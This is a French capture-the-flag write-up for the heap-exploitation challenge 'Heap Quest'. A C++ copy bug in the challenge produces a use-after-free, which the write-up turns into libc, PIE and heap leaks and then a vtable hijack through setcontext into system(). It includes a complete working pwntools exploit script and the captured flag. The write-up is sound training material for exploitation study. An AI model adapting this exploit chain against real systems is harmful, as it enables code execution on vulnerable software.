# Heap Quest — Pwn (dynamic)

- **ID :** 57
- **Catégorie :** pwn
- **Type :** dynamic (500 pts)
- **Auteur :** Al-Wasmo
- **Service :** `nc pwn-heapquest.challenges.bsides.shellmates.club 11406`
- **Fichiers fournis :** `dist.zip` (`chall`, `main.cpp`, `libc.so.6`, `libstdc++.so.6`, `libm.so.6`, `libgcc_s.so.1`, `ld-linux-x86-64.so.2`)
- **Flag :** `shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}`

Le service est un petit RPG écrit en C++ : on peut recruter jusqu'à 8 héros (Warrior, Mage, Archer), les renommer, afficher leur nom, les faire attaquer, et gérer jusqu'à 16 « coffres » (`Chest`) contenant des octets. L'énoncé donne deux pistes : « The appraiser only works on copies » et « Hope your chests follow the rule of three ». La première indique que la fonction d'expertise (`appraise`) travaille sur une copie du coffre ; la seconde rappelle la règle de trois en C++ — constructeur de copie, opérateur d'affectation et destructeur — que la classe `Chest`, qui possède un pointeur brut, ne respecte justement pas. La libc fournie est glibc 2.39 (`Ubuntu GLIBC 2.39-0ubuntu8.9`), avec PIE, full RELRO, NX, canary, tcache et safe-linking.

## Une copie qui libère le coffre

Les deux classes qui nous intéressent sont simples :

```cpp
class Hero {
public:
    std::string name;
    int hp;
    Hero(const char *n, size_t len, int h) : name(n, len), hp(h) {}
    virtual void attack() = 0;
    virtual ~Hero() {}
};

class Chest {
public:
    char  *items = nullptr;
    size_t size  = 0;
    ~Chest() { delete[] items; }
};
```

`Chest` n'a pas de constructeur de copie explicite. Le compilateur génère donc une copie par défaut qui recopie bêtement le pointeur `items` et `size`. Et `appraise` prend justement son argument par valeur :

```cpp
void appraise(Chest c) {
    unsigned long gold = 0;
    for (size_t i = 0; i < c.size; i++)
        gold += (unsigned char)c.items[i];
    printf("The appraiser says this chest is worth %lu gold.\n", gold);
}

void appraise_chest() {
    long idx = get_chest();
    if (idx < 0) return;
    appraise(chests[idx]);   // <-- copie par valeur
}
```

Quand `appraise_chest()` est appelé, une copie `c` partage le pointeur `items` avec `chests[idx]`. À la fin de l'appel, le destructeur de la copie exécute `delete[] c.items`. Le tampon est libéré, mais `chests[idx].items` n'est jamais remis à `NULL`. Le désassemblage de `appraise_chest()` le confirme : après le calcul de la somme, il charge le pointeur copié et appelle `operator delete[]` dessus sans toucher à l'entrée du tableau. On obtient donc une use-after-free : `chests[idx]` pointe encore vers une zone libérée, et les options `open_chest` (lecture) comme `fill_chest` (écriture) continuent d'agir sur ce pointeur mort.

## Les héros, le vptr et le party vector

Les héros sont des objets polymorphiques. Un objet `Hero` fait `0x30` octets, alloué avec `new` (soit un chunk de `0x40`). À l'offset `0x00` se trouve le vptr (`vtable for Warrior + 0x10` par exemple), à l'offset `0x08` l'objet `std::string name` (pointeur, longueur, buffer SSO), et à l'offset `0x28` l'entier `hp`. Pour un nom de 15 caractères ou moins, libstdc++ applique la Small String Optimization : le pointeur de chaîne pointe à l'intérieur de l'objet, précisément à `hero + 0x18`.

L'option `attack` effectue un appel virtuel classique :

```asm
mov  rdi, rax        ; rdi = pointeur du héros
mov  rax, [rax]      ; rax = vptr
call [rax]           ; appelle la première entrée de la vtable
```

Contrôler le contenu de l'objet `Hero`, c'est donc contrôler son vptr et la fonction appelée.

## Premier leak : l'unsorted bin

Les coffres ont une taille imposée entre `0x410` et `0x800`. Une allocation de `0x410` donne un chunk de `0x420`, trop grand pour le tcache (plafonné à `0x410`) : une fois libéré, il atterrit dans l'unsorted bin. Il faut toutefois éviter le piège classique : si le chunk libéré est le dernier alloué, il est adjacent au top chunk et `free` le fusionne avec celui-ci, auquel cas on n'obtient aucun pointeur de la `main_arena`.

On alloue donc d'abord deux coffres de `0x410` : le coffre 0 est la cible, le coffre 1 sert de garde-fou et reste alloué. En appelant `appraise(0)`, le chunk du coffre 0 est libéré dans l'unsorted bin sans être fusionné avec le top. Ses deux premiers qwords contiennent alors `fd` et `bk`, qui pointent tous les deux vers l'unsorted bin, à l'adresse `libc_base + 0x204b20`. Une lecture via `open_chest(0)` sur le pointeur UAF révèle ces pointeurs :

```text
leak1[:32] = 206b2a250b7f0000 206b2a250b7f0000 ...
q0, q1     = 0x7f0b252a6b20 0x7f0b252a6b20
libc_base  = q0 - 0x204b20 = 0x7f0b250a2000
```

La base de la libc est désormais connue.

## Le héros réutilise le chunk libéré

On recrute un héros, par exemple un Warrior nommé `AAAA`. L'allocation de l'objet `Hero` demande `0x30` octets (chunk `0x40`). malloc découpe alors le chunk libéré de `0x420` qui stagne dans l'unsorted bin et retourne son début : l'objet `Hero` se retrouve exactement à l'adresse de `chests[0].items`. Comme le coffre 0 pointe toujours dessus, `open_chest(0)` lit maintenant l'objet C++ :

```text
leak2[:0x60] =
  offset 0x00 : vptr        = base_PIE + 0x5c18   (vtable for Warrior + 0x10)
  offset 0x08 : ptr chaîne  = hero + 0x18         (SSO)
  offset 0x10 : longueur    = 4
  offset 0x18 : "AAAA"
  offset 0x28 : hp          = 0x78
  offset 0x40 : party->members[0] = hero
```

Deux bases tombent d'un coup : `pie_base = vptr - 0x5c18`, et l'adresse exacte de l'objet dans le tas, `hero = ptr_chaine - 0x18`. On pourra donc placer un faux vtable et un contexte à des adresses connues.

Un détail compte pour la suite : le buffer de `0x410` octets du coffre 0 couvre non seulement le chunk du héros (`0x40` octets), mais aussi le chunk suivant, qui est le tableau interne du `std::vector<Hero *> party->members`. Ce tableau se trouve à `hero + 0x40` et contient le pointeur vers le héros. Quand `fill_chest` écrasera tout le buffer, il faudra réécrire `hero` à l'offset `0x40` pour ne pas casser `get_hero()`.

## Détourner attack() avec setcontext

On prépare un payload de `0x410` octets écrit à l'adresse `hero` via `fill_chest(0)`. L'idée est de poser un faux vtable à `hero + 0x300` contenant l'adresse de `setcontext` (`libc_base + 0x4a960`), et de faire pointer le vptr de l'objet à l'offset 0 vers `hero + 0x300`. À l'offset `0x40`, on restaure le pointeur `hero` pour préserver le vecteur.

L'appel virtuel passera donc `rdi = hero` à `setcontext`. Cette fonction lit ses champs à des offsets fixes dans une structure `ucontext_t` : à `+0x68` le futur `rdi` (qu'on met à `hero + 0x380`, où sera écrite la commande), à `+0xa0` le nouveau `rsp` (`hero + 0x288`), à `+0xa8` le nouveau `rip` (`system`), à `+0xe0` un pointeur vers une zone `fpstate` lisible (`hero + 0x180`), et à `+0x1c0` une valeur `mxcsr` valide (`0x1f80`). À `hero + 0x380` on écrit `"cat flag.txt\0"`, et à `hero + 0x288` on place l'adresse de `_exit` pour le retour de `system`.

Quand on choisit l'option 4 (`Attack`) avec l'index 0, le chemin d'exécution devient :

```text
attack() :
  rdi = hero
  rax = [hero]        = hero + 0x300
  call [rax]          = setcontext(rdi = hero)
```

`setcontext` restaure les registres depuis notre `ucontext` et saute sur `system` avec `rdi = "cat flag.txt"`, ce qui affiche le flag. Le retour de `system` part vers `_exit`, qui termine proprement sans repasser par les vérifications de cohérence du tas que notre débordement a corrompu.

Un point d'alignement mérite d'être souligné, car il nous a coûté un premier essai infructueux. Avec `rsp = hero + 0x280`, le programme plantait dans `system`, sur une instruction `movaps %xmm0, 0x50(%rsp)`. L'ABI x86-64 attend en effet `rsp % 16 == 8` à l'entrée d'une fonction, à cause de l'adresse de retour de 8 octets empilée par `call`. En sautant vers `system` via `setcontext`, il faut donc choisir une pile congrue à 8 modulo 16 : `hero + 0x288` convient (0x288 % 16 = 8) et l'exploit passe.

## L'exploit complet

Le script `solve.py` enchaîne toutes ces étapes, avec un mode local qui extrait `dist.zip` au besoin et un mode distant. Il vérifie aussi que `party->members[0]` vaut bien `hero` avant d'envoyer le payload. Le voici en entier :

```python
#!/usr/bin/env python3
"""
Exploit Heap Quest (pwn, BSides Algiers 2k26) — glibc 2.39 / C++ Rule of Three.

Principe :
  1. appraise(Chest c) reçoit un Chest par valeur. Le constructeur de copie par
     défaut copie le pointeur items, puis le destructeur du paramètre fait
     delete[] c.items sans que chests[idx].items soit remis à NULL -> UAF.
  2. Un chunk de taille 0x410 (chunk 0x420) libéré part dans l'unsorted bin :
     open_chest() sur le pointeur mort donne un leak de main_arena -> base libc.
  3. Recruter un héros fait allouer son objet (chunk 0x40) dans le chunk libéré :
     chests[0].items et l'objet Hero partagent la même adresse. open_chest()
     fuit alors le vptr (base PIE) et le pointeur SSO de std::string (adresse
     exacte du héros dans le tas).
  4. On écrase l'objet Hero via fill_chest() : on remplace son vptr par un faux
     vtable contenant setcontext. attack() appelle [vptr] avec rdi = héros.
     setcontext(rdi) restaure rdi/rsp/rip depuis notre ucontext et lance
     system("cat flag.txt").

Usage :
  python3 solve.py local
  python3 solve.py pwn-heapquest.challenges.bsides.shellmates.club:11406
"""
from pwn import *
import sys, os, zipfile, tempfile

context.arch = 'amd64'
context.log_level = 'info'

# Offsets pour la libc fournie (GNU C Library Ubuntu GLIBC 2.39-0ubuntu8.9)
UNSORTED_OFF   = 0x204b20   # fd/bk d'un chunk unsorted = main_arena + 0x60
WARRIOR_VT_OFF = 0x5c18     # vtable for Warrior + 0x10
SETCONTEXT_OFF = 0x4a960
SYSTEM_OFF     = 0x58750
EXIT_OFF       = 0xee300    # _exit


def start(target):
    if target == 'local':
        here = os.path.dirname(os.path.abspath(__file__))
        if os.path.exists(os.path.join(here, 'chall')):
            work = here
        else:
            work = tempfile.mkdtemp(prefix='heapquest_', dir='/tmp')
            with zipfile.ZipFile(os.path.join(here, 'dist.zip')) as z:
                z.extractall(work)
            os.chmod(os.path.join(work, 'chall'), 0o755)
            os.chmod(os.path.join(work, 'ld-linux-x86-64.so.2'), 0o755)
        if not os.path.exists(os.path.join(work, 'flag.txt')):
            with open(os.path.join(work, 'flag.txt'), 'w') as f:
                f.write('shellmates{LOCAL_TEST_FLAG}\n')
        return process(['./ld-linux-x86-64.so.2', '--library-path', '.', './chall'], cwd=work)
    host, port = target.rsplit(':', 1)
    return remote(host, int(port))


def wait_menu(p):
    p.recvuntil(b'> ')


def new_chest(p, idx, size):
    wait_menu(p); p.sendline(b'5')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Size: '); p.sendline(str(size).encode())
    p.recvuntil(b'Chest placed.\n')


def open_chest(p, idx, size):
    wait_menu(p); p.sendline(b'6')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Contents: ')
    data = p.recvn(size)
    p.recvuntil(b'\n')
    return data


def appraise(p, idx):
    wait_menu(p); p.sendline(b'8')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'gold.\n')


def recruit(p, cls, name):
    wait_menu(p); p.sendline(b'1')
    p.recvuntil(b'Class (1. Warrior  2. Mage  3. Archer): '); p.sendline(str(cls).encode())
    p.recvuntil(b'Name length: '); p.sendline(str(len(name)).encode())
    p.recvuntil(b'Name: '); p.send(name)
    p.recvuntil(b'joined the party.\n')


def fill_chest(p, idx, data, size):
    wait_menu(p); p.sendline(b'7')
    p.recvuntil(b'Chest index: '); p.sendline(str(idx).encode())
    p.recvuntil(b'Contents: ')
    p.send(data.ljust(size, b'\x00'))
    p.recvuntil(b'Chest filled.\n')


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'local'
    p = start(target)
    SIZE = 0x410

    # 1) Chest 0 = cible, chest 1 = garde-fou (empêche la fusion avec le top).
    new_chest(p, 0, SIZE)
    new_chest(p, 1, SIZE)

    # 2) Appraise copie le Chest par valeur et libère items -> UAF, chunk unsorted.
    appraise(p, 0)

    # 3) Fuite libc depuis le unsorted bin.
    leak = open_chest(p, 0, SIZE)
    libc_base = u64(leak[0:8]) - UNSORTED_OFF
    log.info(f'libc leak = {u64(leak[0:8]):#x} -> libc_base = {libc_base:#x}')

    # 4) Le héros (new Warrior) réutilise le début du chunk libéré de chest 0.
    recruit(p, 1, b'AAAA')

    # 5) Le contenu du héros est lisible via chest 0 : vptr (PIE) + ptr SSO (heap).
    leak2 = open_chest(p, 0, SIZE)
    vptr = u64(leak2[0x00:0x08])
    sso_ptr = u64(leak2[0x08:0x10])
    pie_base = vptr - WARRIOR_VT_OFF
    hero = sso_ptr - 0x18
    log.info(f'vptr={vptr:#x} pie_base={pie_base:#x} sso_ptr={sso_ptr:#x} hero={hero:#x}')
    assert leak2[0x40:0x48] == p64(hero), 'party->members[0] inattendu'

    # 6) ucontext + faux vtable dans le chunk du héros.
    VTABLE = 0x300
    FPSTATE = 0x180
    STACK = 0x288   # 0x288 % 16 == 8 : alignement ABI attendu à l'entrée de system()
    CMD = 0x380

    payload = bytearray(SIZE)
    def q(off, val):
        payload[off:off+8] = p64(val)

    q(0x00, hero + VTABLE)           # vptr -> faux vtable
    q(0x40, hero)                    # party->members[0], à préserver (offset 0x40)
    q(0x68, hero + CMD)              # ucontext: rdi = "cat flag.txt"
    q(0xa0, hero + STACK)            # ucontext: rsp
    q(0xa8, libc_base + SYSTEM_OFF)  # ucontext: rip = system
    q(0xe0, hero + FPSTATE)          # ucontext: fpstate lisible
    payload[0x1c0:0x1c4] = p32(0x1f80)  # ucontext: mxcsr valide
    q(STACK, libc_base + EXIT_OFF)   # retour de system -> _exit
    q(VTABLE, libc_base + SETCONTEXT_OFF)
    payload[CMD:CMD+len(b'cat flag.txt\x00')] = b'cat flag.txt\x00'

    # 7) Écraser l'objet Hero par l'UAF puis déclencher attack().
    fill_chest(p, 0, bytes(payload), SIZE)
    wait_menu(p); p.sendline(b'4')
    p.recvuntil(b'Hero index: '); p.sendline(b'0')

    out = p.recvall(timeout=5)
    print(out.decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
```

Après un test en local, on lance le même script contre le service distant :

```text
$ python3 solve.py pwn-heapquest.challenges.bsides.shellmates.club:11406
[+] Opening connection to pwn-heapquest... on port 11406: Done
[*] libc leak = 0x7f09f8c4ab20 -> libc_base = 0x7f09f8a46000
[*] vptr=0x55e4aee3ec18 pie_base=0x55e4aee39000 sso_ptr=0x55e4aee522e8 hero=0x55e4aee522d0
shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}
```

Le flag sort directement après l'appel `attack()` : `setcontext` a basculé vers `system("cat flag.txt")`, puis `_exit` a refermé le processus sans laisser de trace d'erreur.

```text
shellmates{l4rg3b1n_gr3w_th3_p4rty_0n_4_h34p_qu3st}
```
